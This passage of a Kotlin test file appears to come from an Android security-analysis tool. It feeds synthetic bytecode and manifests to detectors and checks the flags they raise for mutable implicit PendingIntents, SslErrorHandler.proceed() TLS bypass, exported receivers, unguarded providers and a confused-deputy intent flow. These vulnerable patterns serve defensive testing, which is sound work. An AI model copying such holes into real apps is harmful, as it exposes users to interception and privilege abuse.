        val intentSetPkg = ImmutableMethodReference(
            "Landroid/content/Intent;", "setPackage", listOf("Ljava/lang/String;"), "Landroid/content/Intent;"
        )
        val piGetBroadcast = ImmutableMethodReference(
            "Landroid/app/PendingIntent;", "getBroadcast",
            listOf("Landroid/content/Context;", "I", "Landroid/content/Intent;", "I"), "Landroid/app/PendingIntent;"
        )
        val sslProceed = ImmutableMethodReference("Landroid/webkit/SslErrorHandler;", "proceed", emptyList(), "V")

        val detector = SecurityPatternDetector(testEngine())

        // 1. Implicit Intent + FLAG_MUTABLE (0x02000000) -> MUTABLE_IMPLICIT_PENDING_INTENT
        val mutableImplicit = listOf(
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.app.DO_WORK")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, intentInitAction),
            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
            ImmutableInstruction31i(Opcode.CONST, 3, 0x02000000),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 4, 5, 2, 0, 3, 0, piGetBroadcast),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        detector.processMethod("Lapp/PiTest;", "mutableImplicit", mutableImplicit, isProvider = false)

        // 2. Implicit Intent + 0 flags -> UNFLAGGED_IMPLICIT_PENDING_INTENT
        val unflaggedImplicit = listOf(
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.app.DO_WORK")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, intentInitAction),
            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
            ImmutableInstruction11n(Opcode.CONST_4, 3, 0),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 4, 5, 2, 0, 3, 0, piGetBroadcast),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        detector.processMethod("Lapp/PiTest;", "unflaggedImplicit", unflaggedImplicit, isProvider = false)

        // 3. Implicit Intent + (FLAG_UPDATE_CURRENT | FLAG_IMMUTABLE) via OR_INT -> SAFE (must NOT flag)
        val immutableImplicit = listOf(
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.app.DO_WORK")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, intentInitAction),
            ImmutableInstruction31i(Opcode.CONST, 2, 0x08000000),
            ImmutableInstruction31i(Opcode.CONST, 3, 0x04000000),
            ImmutableInstruction23x(Opcode.OR_INT, 3, 2, 3),
            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 4, 5, 2, 0, 3, 0, piGetBroadcast),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        detector.processMethod("Lapp/PiTest;", "immutableImplicit", immutableImplicit, isProvider = false)

        // 4. Explicit Intent(ctx, Cls) + FLAG_MUTABLE -> SAFE (must NOT flag)
        val mutableExplicitCls = listOf(
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction21c(Opcode.CONST_CLASS, 1, ImmutableTypeReference("Lapp/TargetReceiver;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 0, 5, 1, 0, 0, intentInitClass),
            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
            ImmutableInstruction31i(Opcode.CONST, 3, 0x02000000),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 4, 5, 2, 0, 3, 0, piGetBroadcast),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        detector.processMethod("Lapp/PiTest;", "mutableExplicitCls", mutableExplicitCls, isProvider = false)

        // 5. Explicit setPackage("com.app") + FLAG_MUTABLE -> SAFE (must NOT flag)
        val mutableExplicitPkg = listOf(
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.app.DO_WORK")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, intentInitAction),
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.app")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, intentSetPkg),
            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
            ImmutableInstruction31i(Opcode.CONST, 3, 0x02000000),
            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 4, 5, 2, 0, 3, 0, piGetBroadcast),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        detector.processMethod("Lapp/PiTest;", "mutableExplicitPkg", mutableExplicitPkg, isProvider = false)

        // 6. SslErrorHandler.proceed() -> SSL_ERROR_PROCEED
        val sslInstrs = listOf(
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, sslProceed),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        detector.processMethod("Lapp/WebClient;", "onReceivedSslError", sslInstrs, isProvider = false)

        val findings = detector.getResults()
        assertThat(findings.map { "${it.sourceMethod}:${it.category}" }).containsExactly(
            "mutableImplicit:MUTABLE_IMPLICIT_PENDING_INTENT",
            "unflaggedImplicit:UNFLAGGED_IMPLICIT_PENDING_INTENT",
            "onReceivedSslError:SSL_ERROR_PROCEED"
        )
    }

    @Test
    fun `SecurityAnalyzer filters OEM broadcasts, gates legacy flags by targetSdk, and avoids speculative WebView bridge warnings`() {
        val manifest = ManifestAnalysis(
            packageName = "com.example.app",
            activities = listOf(
                ExportedComponent(
                    name = "com.example.app.ExportedWebActivity",
                    isExported = true,
                    permission = null,
                    intentFilters = emptyList()
                )
            ),
            services = emptyList(),
            receivers = emptyList(),
            providers = emptyList(),
            customPermissions = emptyList(),
            targetSdkVersion = 30
        )
        val dex = DexAnalysis(
            packageName = "com.example.app",
            contentProviderUris = emptyList(),
            intentExtras = emptyList(),
            fileProviderPaths = emptyList(),
            rawContentUriStrings = emptyList(),
            dynamicReceivers = listOf(
                // Exported custom action -> HIGH
                DynamicReceiverInfo("Lapp/R1;", listOf("com.example.CUSTOM_EXP"), null, true, "Lcom/example/app/Svc;", "onCreate"),
                // Legacy/unspecified custom action (targetSdk=30 < 34) -> MEDIUM
                DynamicReceiverInfo("Lapp/R2;", listOf("com.example.CUSTOM_LEG"), null, null, "Lcom/example/app/Svc2;", "onCreate"),
                // NOT_EXPORTED -> ignored
                DynamicReceiverInfo("Lapp/R3;", listOf("com.example.PRIVATE"), null, false, "Lcom/example/app/Svc3;", "onCreate"),
                // Permission-guarded -> ignored
                DynamicReceiverInfo("Lapp/R4;", listOf("com.example.PERM"), "com.example.SIG_PERM", true, "Lcom/example/app/Svc4;", "onCreate"),
                // System broadcast -> ignored
                DynamicReceiverInfo("Lapp/R5;", listOf("android.net.conn.CONNECTIVITY_CHANGE"), null, true, "Lcom/example/app/Svc5;", "onCreate"),
                // OEM platform broadcast (Meta Quest) -> ignored
                DynamicReceiverInfo("Lapp/R6;", listOf("com.oculus.intent.action.MOUNT_STATE_CHANGED"), null, true, "Lcom/example/app/Svc6;", "onCreate")
            ),
            webViewBridges = listOf(
                // Standalone bridge without tainted URL flow -> inventory only, NO speculative warning
                WebViewBridgeInfo("extBridge", "Lapp/B1;", listOf("exec(String)"), "Lcom/example/app/ExportedWebActivity;", "onCreate")
            )
        )
        val patterns = listOf(
            SecurityPatternDetector.DetectedPattern("MUTABLE_IMPLICIT_PENDING_INTENT", "mutable pi", "Lcom/example/app/Svc;", "m1"),
            SecurityPatternDetector.DetectedPattern("UNFLAGGED_IMPLICIT_PENDING_INTENT", "unflagged pi", "Lcom/example/app/Svc;", "m2"),
            SecurityPatternDetector.DetectedPattern("SSL_ERROR_PROCEED", "SslErrorHandler.proceed() ignores TLS certificate errors", "Lcom/example/app/Tls;", "onReceivedSslError")
        )

        val warnings = SecurityAnalyzer().analyze(manifest, dex, dexPatterns = patterns)
        assertThat(warnings.map { "${it.severity}:${it.category}:${it.evidence}" }).containsExactly(
            "HIGH:EXPORTED_DYNAMIC_RECEIVER:com.example.CUSTOM_EXP",
            "MEDIUM:EXPORTED_DYNAMIC_RECEIVER:com.example.CUSTOM_LEG",
            "HIGH:MUTABLE_IMPLICIT_PENDING_INTENT:mutable pi",
            "MEDIUM:MUTABLE_IMPLICIT_PENDING_INTENT:unflagged pi",
            "HIGH:SSL_ERROR_PROCEED:SslErrorHandler.proceed() ignores TLS certificate errors"
        )

        // On targetSdk >= 34, unflagged PendingIntent and legacy flagless dynamic receiver are suppressed
        val modernWarnings = SecurityAnalyzer().analyze(manifest.copy(targetSdkVersion = 34), dex, dexPatterns = patterns)
        assertThat(modernWarnings.map { "${it.severity}:${it.category}:${it.evidence}" }).containsExactly(
            "HIGH:EXPORTED_DYNAMIC_RECEIVER:com.example.CUSTOM_EXP",
            "HIGH:MUTABLE_IMPLICIT_PENDING_INTENT:mutable pi",
            "HIGH:SSL_ERROR_PROCEED:SslErrorHandler.proceed() ignores TLS certificate errors"
        )
    }

    @Test
    fun `SecurityPatternDetector extracts verified OutgoingIntentInfo with incoming-data taint and BinaryManifestParser reads targetSdk and permissions`() {
        val getStrExtra = ImmutableMethodReference(
            "Landroid/content/Intent;", "getStringExtra", listOf("Ljava/lang/String;"), "Ljava/lang/String;"
        )
        val intentInit = ImmutableMethodReference("Landroid/content/Intent;", "<init>", listOf("Ljava/lang/String;"), "V")
        val setClassName = ImmutableMethodReference(
            "Landroid/content/Intent;", "setClassName", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Landroid/content/Intent;"
        )
        val putExtra = ImmutableMethodReference(
            "Landroid/content/Intent;", "putExtra", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Landroid/content/Intent;"
        )
        val startService = ImmutableMethodReference(
            "Landroid/content/Context;", "startService", listOf("Landroid/content/Intent;"), "Landroid/content/ComponentName;"
        )

        val instructions = listOf(
            // Read incoming extra -> v2 tainted
            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("cmd")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 6, 1, 0, 0, 0, getStrExtra),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
            // Build outgoing Intent targeting com.victim.app/.AdminService with tainted extra
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("com.victim.ACTION_RUN")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 3, 0, 0, 0, intentInit),
            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("com.victim.app")),
            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference(".AdminService")),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 4, 5, 0, 0, setClassName),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 1, 2, 0, 0, putExtra),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 7, 0, 0, 0, 0, startService),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val detector = SecurityPatternDetector(testEngine())
        detector.processMethod("Lcom/deputy/app/EntryActivity;", "onCreate", instructions, isProvider = false)

        val outgoing = detector.getOutgoingIntents()
        assertThat(outgoing).hasSize(1)
        val edge = outgoing.single()
        assertThat(edge.launchMethod).isEqualTo("startService")
        assertThat(edge.targetPackage).isEqualTo("com.victim.app")
        assertThat(edge.targetComponent).isEqualTo("com.victim.app.AdminService")
        assertThat(edge.action).isEqualTo("com.victim.ACTION_RUN")
        assertThat(edge.carriesIncomingData).isTrue()

        // Verify BinaryManifestParser extracts targetSdkVersion and permissionProtectionLevels from testapp.apk
        val stream = javaClass.getResourceAsStream("/testapp.apk")
            ?: error("testapp.apk missing from test resources")
        val tmp = File.createTempFile("testapp-perms", ".apk")
        tmp.deleteOnExit()
        stream.use { input -> tmp.outputStream().use { input.copyTo(it) } }
        val parsed = BinaryManifestParser().parseFromApk(tmp.absolutePath)
        assertThat(parsed.targetSdkVersion).isGreaterThan(0)
        assertThat(parsed.permissionProtectionLevels).isNotEmpty()
    }

    @Test
    fun `SecurityPatternDetector and SecurityAnalyzer exclude intra-app Context Intents and standard framework services`() {
        val intentCtxClsInit = ImmutableMethodReference(
            "Landroid/content/Intent;", "<init>",
            listOf("Landroid/content/Context;", "Ljava/lang/Class;"), "V"
        )
        val getPackageName = ImmutableMethodReference(
            "Landroid/content/Context;", "getPackageName", emptyList(), "Ljava/lang/String;"
        )
        val compNameInit = ImmutableMethodReference(
            "Landroid/content/ComponentName;", "<init>",
            listOf("Ljava/lang/String;", "Ljava/lang/String;"), "V"
        )
        val intentEmptyInit = ImmutableMethodReference("Landroid/content/Intent;", "<init>", emptyList(), "V")
        val setComponent = ImmutableMethodReference(
            "Landroid/content/Intent;", "setComponent",
            listOf("Landroid/content/ComponentName;"), "Landroid/content/Intent;"
        )
        val startService = ImmutableMethodReference(
            "Landroid/content/Context;", "startService",
            listOf("Landroid/content/Intent;"), "Landroid/content/ComponentName;"
        )
        val sendBroadcast = ImmutableMethodReference(
            "Landroid/content/Context;", "sendBroadcast",
            listOf("Landroid/content/Intent;"), "V"
        )

        // 1. Intra-app Intent(ctx, SystemForegroundService::class.java) -> MUST NOT produce cross-app outgoing intent
        val intraAppService = listOf(
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction21c(Opcode.CONST_CLASS, 1, ImmutableTypeReference("Landroidx/work/impl/foreground/SystemForegroundService;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 0, 5, 1, 0, 0, intentCtxClsInit),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 0, 0, 0, 0, startService),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )
        // 2. Intra-app ComponentName(ctx.getPackageName(), "androidx.profileinstaller.ProfileInstallReceiver") -> MUST NOT produce cross-app outgoing intent
        val intraAppGetPkg = listOf(
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 5, 0, 0, 0, 0, getPackageName),
            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("androidx.profileinstaller.ProfileInstallReceiver")),
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Landroid/content/ComponentName;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 3, 1, 2, 0, 0, compNameInit),
            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, intentEmptyInit),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 3, 0, 0, 0, setComponent),
            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 0, 0, 0, 0, sendBroadcast),
            ImmutableInstruction10x(Opcode.RETURN_VOID)
        )

        val detector = SecurityPatternDetector(testEngine(), packageName = "com.app.a")
        detector.processMethod("Lcom/app/a/WorkerHelper;", "start", intraAppService, isProvider = false)
        detector.processMethod("Lcom/app/a/ProfileHelper;", "notify", intraAppGetPkg, isProvider = false)
        assertThat(detector.getOutgoingIntents()).isEmpty()

        // 3. Standard framework Services (MEDIA_BUTTON, CarAppService, HealthDataSdkService) must NOT warn;
        //    custom unprotected exported Service MUST warn; non-exported/library components must NOT cross-link.
        val manifest = ManifestAnalysis(
            packageName = "com.app.b",
            activities = emptyList(),
            services = listOf(
                ExportedComponent(
                    name = "androidx.work.impl.foreground.SystemForegroundService",
                    isExported = false,
                    permission = null,
                    intentFilters = emptyList()
                ),
                ExportedComponent(
                    name = "com.app.b.PlayerService",
                    isExported = true,
                    permission = null,
                    intentFilters = listOf(
                        com.droidprobe.app.data.model.IntentFilterInfo(
                            actions = listOf("android.intent.action.MEDIA_BUTTON", "android.media.browse.MediaBrowserService"),
                            categories = emptyList(),
                            dataSchemes = emptyList(),
                            dataAuthorities = emptyList(),
                            dataPaths = emptyList(),
                            mimeTypes = emptyList()
                        )
                    )
                ),
                ExportedComponent(
                    name = "com.app.b.CarService",
                    isExported = true,
                    permission = null,
                    intentFilters = listOf(
                        com.droidprobe.app.data.model.IntentFilterInfo(
                            actions = listOf("androidx.car.app.CarAppService"),
                            categories = emptyList(),
                            dataSchemes = emptyList(),
                            dataAuthorities = emptyList(),
                            dataPaths = emptyList(),
                            mimeTypes = emptyList()
                        )
                    )
                ),
                ExportedComponent(
                    name = "com.app.b.HealthSdkService",
                    isExported = true,
                    permission = null,
                    intentFilters = listOf(
                        com.droidprobe.app.data.model.IntentFilterInfo(
                            actions = listOf("androidx.health.platform.client.ACTION_BIND_SDK_SERVICE"),
                            categories = emptyList(),
                            dataSchemes = emptyList(),
                            dataAuthorities = emptyList(),
                            dataPaths = emptyList(),
                            mimeTypes = emptyList()
                        )
                    )
                ),
                ExportedComponent(
                    name = "com.app.b.CustomUnprotectedService",
                    isExported = true,
                    permission = null,
                    intentFilters = emptyList()
                )
            ),
            receivers = listOf(
                ExportedComponent(
                    name = "androidx.profileinstaller.ProfileInstallReceiver",
                    isExported = true,
                    permission = "android.permission.DUMP",
                    intentFilters = emptyList()
                )
            ),
            providers = emptyList(),
            customPermissions = emptyList()
        )
        val emptyDex = DexAnalysis(
            packageName = "com.app.b",
            contentProviderUris = emptyList(),
            intentExtras = emptyList(),
            fileProviderPaths = emptyList(),
            rawContentUriStrings = emptyList()
        )
        val singleWarnings = SecurityAnalyzer().analyze(manifest, emptyDex, dexPatterns = emptyList())
        assertThat(singleWarnings.map { "${it.severity}:${it.category}:${it.componentName}" })
            .containsExactly("MEDIUM:UNPROTECTED_SERVICE:com.app.b.CustomUnprotectedService")

        // Even if an external summary had unresolved targetPackage=null for a bundled library class or non-exported service,
        // analyzeCrossApp must NOT generate a false cross-app link!
        val otherApp = CrossAppSummary(
            packageName = "com.app.a",
            appName = "AppA",
            outgoingIntents = listOf(
                com.droidprobe.app.data.model.CrossAppOutgoingIntent(
                    sourceClass = "Landroidx/work/impl/foreground/SystemForegroundDispatcher;",
                    launchMethod = "startService",
                    targetPackage = null,
                    targetComponent = "androidx.work.impl.foreground.SystemForegroundService"
                ),
                com.droidprobe.app.data.model.CrossAppOutgoingIntent(
                    sourceClass = "Landroidx/profileinstaller/Helper;",
                    launchMethod = "sendBroadcast",
                    targetPackage = null,
                    targetComponent = "androidx.profileinstaller.ProfileInstallReceiver"
                )
            )
        )
        val cross = SecurityAnalyzer().analyzeCrossApp(manifest, emptyDex, listOf(otherApp))
        assertThat(cross.warnings).isEmpty()
        assertThat(cross.ipcLinks).isEmpty()
    }

    // ==================== Bytecode Access-Control, R8 Merging & Cross-App Symmetry ====================

    @Test
    fun `ComponentAccessAnalyzer verifies provider runtime guards stubs normal permissions and large-method helpers`() {
        val checkCallingPerm = ImmutableMethodReference(
            "Landroid/content/Context;", "checkCallingPermission", listOf("Ljava/lang/String;"), "I"
        )
        val getContext = ImmutableMethodReference(
            "Landroid/content/ContentProvider;", "getContext", emptyList(), "Landroid/content/Context;"
        )
        val getCallingPkg = ImmutableMethodReference(
            "Landroid/content/ContentProvider;", "getCallingPackage", emptyList(), "Ljava/lang/String;"
        )
        val getPkgInfo = ImmutableMethodReference(
            "Landroid/content/pm/PackageManager;", "getPackageInfo", listOf("Ljava/lang/String;", "I"), "Landroid/content/pm/PackageInfo;"
        )
        val signingInfoField = ImmutableFieldReference(
            "Landroid/content/pm/PackageInfo;", "signingInfo", "Landroid/content/pm/SigningInfo;"
        )
        val unsupportedInit = ImmutableMethodReference(
            "Ljava/lang/UnsupportedOperationException;", "<init>", emptyList(), "V"
        )
        val objHashCode = ImmutableMethodReference("Ljava/lang/Object;", "hashCode", emptyList(), "I")

        // 1. Provider with 70 external helper calls + same-class guard helper l()Z calling checkCallingPermission (dangerous)
        val noiseClasses = (0 until 70).map { idx ->
            ImmutableClassDef(
                "Lcom/test/Noise$idx;",
                AccessFlags.PUBLIC.value,
                "Ljava/lang/Object;",
                null, null, null, null,
                listOf(
                    ImmutableMethod(
                        "Lcom/test/Noise$idx;", "noop", emptyList(), "V",
                        AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null,
                        ImmutableMethodImplementation(1, listOf(ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                    )
                )
            )
        }
        val queryWithManyCalls = buildList {
            for (idx in 0 until 70) {
                add(
                    ImmutableInstruction35c(
                        Opcode.INVOKE_STATIC, 0, 0, 0, 0, 0, 0,
                        ImmutableMethodReference("Lcom/test/Noise$idx;", "noop", emptyList(), "V")
                    )
                )
            }
            add(
                ImmutableInstruction35c(
                    Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0,
                    ImmutableMethodReference("Lcom/test/GuardedProv;", "checkAccess", emptyList(), "Z")
                )
            )
            add(ImmutableInstruction11n(Opcode.CONST_4, 0, 0))
            add(ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0))
        }
        val guardedProv = ImmutableClassDef(
            "Lcom/test/GuardedProv;", AccessFlags.PUBLIC.value, "Landroid/content/ContentProvider;",
            null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/GuardedProv;", "checkAccess", emptyList(), "Z",
                    AccessFlags.PRIVATE.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, getContext),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.test.perm.DANGEROUS")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, checkCallingPerm),
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 1),
                            ImmutableInstruction11x(Opcode.RETURN, 0)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/GuardedProv;", "query", emptyList(), "Landroid/database/Cursor;",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(2, queryWithManyCalls, null, null)
                )
            )
        )

        // 2. Provider with throwing stubs for query/delete and signature-verified openFile
        val stubThrowBody = ImmutableMethodImplementation(
            2,
            listOf(
                ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/lang/UnsupportedOperationException;")),
                ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, unsupportedInit),
                ImmutableInstruction11x(Opcode.THROW, 0)
            ),
            null, null
        )
        val sigProv = ImmutableClassDef(
            "Lcom/test/SigProv;", AccessFlags.PUBLIC.value, "Landroid/content/ContentProvider;",
            null, null, null, null,
            listOf(
                ImmutableMethod("Lcom/test/SigProv;", "query", emptyList(), "Landroid/database/Cursor;", AccessFlags.PUBLIC.value, null, null, stubThrowBody),
                ImmutableMethod("Lcom/test/SigProv;", "delete", emptyList(), "I", AccessFlags.PUBLIC.value, null, null, stubThrowBody),
                ImmutableMethod(
                    "Lcom/test/SigProv;", "openFile", emptyList(), "Landroid/os/ParcelFileDescriptor;",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getCallingPkg),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 2, 0, 1, 0, 0, getPkgInfo),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 1, 0, signingInfoField),
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 0),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )

        // 3. Provider guarded only by a normal-level permission on query and completely unguarded on delete
        val weakProv = ImmutableClassDef(
            "Lcom/test/WeakProv;", AccessFlags.PUBLIC.value, "Landroid/content/ContentProvider;",
            null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/WeakProv;", "query", emptyList(), "Landroid/database/Cursor;",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, getContext),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.test.perm.NORMAL")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, checkCallingPerm),
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 0),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/WeakProv;", "delete", emptyList(), "I",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        2,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, objHashCode),
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 1),
                            ImmutableInstruction11x(Opcode.RETURN, 0)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(guardedProv, sigProv, weakProv, *noiseClasses.toTypedArray())
        val hierarchy = classes.mapValues { (_, c) -> c.superclass ?: "Ljava/lang/Object;" }
        val analyzer = ComponentAccessAnalyzer(testEngine(classes, hierarchy))

        val manifest = ManifestAnalysis(
            packageName = "com.test",
            activities = emptyList(),
            services = emptyList(),
            receivers = emptyList(),
            providers = listOf(
                ProviderComponent("com.test.GuardedProv", "com.test.guarded", true, null, null, null, false, emptyList()),
                ProviderComponent("com.test.SigProv", "com.test.sig", true, null, null, null, false, emptyList()),
                ProviderComponent("com.test.WeakProv", "com.test.weak", true, "com.test.perm.NORMAL", null, null, false, emptyList())
            ),
            customPermissions = listOf("com.test.perm.DANGEROUS", "com.test.perm.NORMAL"),
            customPermissionProtectionLevels = mapOf(
                "com.test.perm.DANGEROUS" to "dangerous",
                "com.test.perm.NORMAL" to "normal"
            )
        )

        val pGuarded = analyzer.analyzeProvider(manifest.providers[0], manifest)!!
        assertThat(pGuarded.implementedMethods).containsExactly("query")
        assertThat(pGuarded.unguardedMethods).isEmpty()
        assertThat(pGuarded.runtimeEnforcedPermissions).contains("com.test.perm.DANGEROUS")

        val pSig = analyzer.analyzeProvider(manifest.providers[1], manifest)!!
        assertThat(pSig.implementedMethods).containsExactly("openFile")
        assertThat(pSig.unguardedMethods).isEmpty()
        assertThat(pSig.hasCallerIdentityCheck).isTrue()

        val pWeak = analyzer.analyzeProvider(manifest.providers[2], manifest)!!
        assertThat(pWeak.unguardedMethods).containsExactly("query", "delete")
        assertThat(pWeak.weakPermissionMethods).containsEntry("query", "com.test.perm.NORMAL")

        val emptyDex = DexAnalysis(
            packageName = "com.test",
            contentProviderUris = emptyList(),
            intentExtras = emptyList(),
            fileProviderPaths = emptyList(),
            rawContentUriStrings = emptyList()
        )
        val warnings = SecurityAnalyzer().analyze(
            manifest = manifest,
            dex = emptyDex,
            dexPatterns = emptyList(),
            providerAccessProfiles = mapOf(
                "com.test.GuardedProv" to pGuarded,
                "com.test.SigProv" to pSig,
                "com.test.WeakProv" to pWeak
            )
        )
        assertThat(warnings.map { "${it.severity}:${it.category}:${it.componentName}" })
            .containsExactly("HIGH:UNPROTECTED_PROVIDER:com.test.WeakProv")
    }

    @Test
    fun `ComponentAccessAnalyzer traces Service onBind builder delegates and flags unguarded start services`() {
        val getCallingUid = ImmutableMethodReference("Landroid/os/Binder;", "getCallingUid", emptyList(), "I")
        val isGoogleSigned = ImmutableMethodReference(
            "Lcom/google/android/gms/common/GoogleSignatureVerifier;", "isUidGoogleSigned", listOf("I"), "Z"
        )
        val buildRef = ImmutableMethodReference(
            "Lcom/test/DelegateBuilder;", "build", emptyList(), "Lcom/test/DelegateBinder;"
        )
        val asBinderRef = ImmutableMethodReference(
            "Lcom/test/DelegateBinder;", "asBinder", emptyList(), "Landroid/os/IBinder;"
        )
        val delegateField = ImmutableFieldReference(
            "Lcom/test/BoundGuardedService;", "mDelegate", "Lcom/test/DelegateBinder;"
        )
        val binderInit = ImmutableMethodReference("Lcom/test/DelegateBinder;", "<init>", emptyList(), "V")
        val objHashCode = ImmutableMethodReference("Ljava/lang/Object;", "hashCode", emptyList(), "I")

        val delegateBinder = ImmutableClassDef(
            "Lcom/test/DelegateBinder;", AccessFlags.PUBLIC.value, "Landroid/os/Binder;",
            null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/DelegateBinder;", "onTransact", emptyList(), "Z",
